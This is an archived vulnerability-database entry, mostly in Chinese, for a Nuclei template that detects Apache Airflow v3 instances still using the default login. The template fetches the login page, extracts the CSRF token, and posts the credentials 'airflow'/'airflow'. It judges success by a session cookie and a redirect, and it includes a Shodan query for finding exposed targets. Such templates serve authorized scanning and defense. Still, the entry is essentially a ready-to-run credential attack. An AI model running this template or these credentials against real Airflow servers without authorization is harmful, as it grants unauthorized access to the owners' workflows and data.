---
title: 'airflow-v3-default-login: Apache Airflow v3 Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Airflow
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/airflow-v3-default-login.yaml
biupoc_url: https://poc.biu.life/ti/caMadtACuGwxZsVvASGG_UWegHbcoyDJRdMfxgK_ZOECPL21YBKk725VgLlsBX2jNLY4brPwdrUOMXYxWtXCaWzOTkw2nYw
references:
- https://pentest-tools.com/vulnerabilities-exploits/apache-airflow-v3-default-login_27300
- https://airflow.apache.org/docs/apache-airflow/stable/core-concepts/auth-manager/simple/index.html
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/airflow-default-credentials.yaml
- https://stackoverflow.com/questions/66160780/first-time-login-to-apache-airflow-asks-for-username-and-password-what-is-the-u
- https://airflow.apache.org/docs/apache-airflow/stable/start.html
- https://github.com/apache/airflow/discussions/54094
- https://medium.com/@diveshkumarchordia/%EF%B8%8F-getting-started-with-apache-airflow-3-x-a-chronological-troubleshooting-guide-fd22ed755c03
- https://airflow.apache.org/docs/apache-airflow/stable/core-concepts/auth-manager/index.html
- https://www.reddit.com/r/apache_airflow/comments/1ndxjl6/airflow_in_docker_container_default_user_name/
---

# airflow-v3-default-login: Apache Airflow v3 Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/caMadtACuGwxZsVvASGG_UWegHbcoyDJRdMfxgK_ZOECPL21YBKk725VgLlsBX2jNLY4brPwdrUOMXYxWtXCaWzOTkw2nYw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Airflow
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache Airflow v3 default login credentials were discovered.

## PoC

```yaml
id: airflow-v3-default-login

info:
  name: Apache Airflow v3 Default Login
  author: pdteam
  severity: high
  description: Apache Airflow v3 default login credentials were discovered.
  reference:
    - https://airflow.apache.org/docs/apache-airflow/stable/start/docker.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    product: airflow
    vendor: apache
    max-request: 2
    shodan-query: title:"Airflow"
  tags: airflow,default-login,apache,vuln

http:
  - raw:
      - |
        GET /auth/login/ HTTP/1.1
        Host: {{Hostname}}
        Origin: {{BaseURL}}

      - |
        POST /auth/login/ HTTP/1.1
        Host: {{Hostname}}
        Origin: {{BaseURL}}
        Content-Type: application/x-www-form-urlencoded
        Referer: {{BaseURL}}/auth/login

        username={{username}}&password={{password}}&_csrf_token={{csrf_token}}

    attack: pitchfork
    payloads:
      username:
        - airflow
      password:
        - airflow

    extractors:
      - type: regex
        name: csrf_token
        group: 1
        internal: true
        regex:
          - type="hidden" value="(.*?)">

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - 'contains(body_1, "Airflow") && status_code_2 == 302'
          - 'contains(body_2, "You should be redirected automatically")'
          - 'contains(header_2, "session=")'
          - '!contains(location_2, "/login")'
        condition: and
# digest: 4b0a00483046022100ed41fd1b7b8acde3605bc79c67c7ed963d22932ac2ad56d3aa4ffadc90fab964022100e42bf63d5f76a289cb3ca462c5a8fd68f34453619c877bc60da873fdd2bd4756:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_airflow-v3-default-login-apache-airflow-v3-default-login.yaml`](../../pocs/2025/2025_airflow-v3-default-login-apache-airflow-v3-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/airflow-v3-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/apache-airflow-v3-default-login_27300
- https://airflow.apache.org/docs/apache-airflow/stable/core-concepts/auth-manager/simple/index.html
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/airflow-default-credentials.yaml
- https://stackoverflow.com/questions/66160780/first-time-login-to-apache-airflow-asks-for-username-and-password-what-is-the-u
- https://airflow.apache.org/docs/apache-airflow/stable/start.html
- https://github.com/apache/airflow/discussions/54094
- https://medium.com/@diveshkumarchordia/%EF%B8%8F-getting-started-with-apache-airflow-3-x-a-chronological-troubleshooting-guide-fd22ed755c03
- https://airflow.apache.org/docs/apache-airflow/stable/core-concepts/auth-manager/index.html
- https://www.reddit.com/r/apache_airflow/comments/1ndxjl6/airflow_in_docker_container_default_user_name/
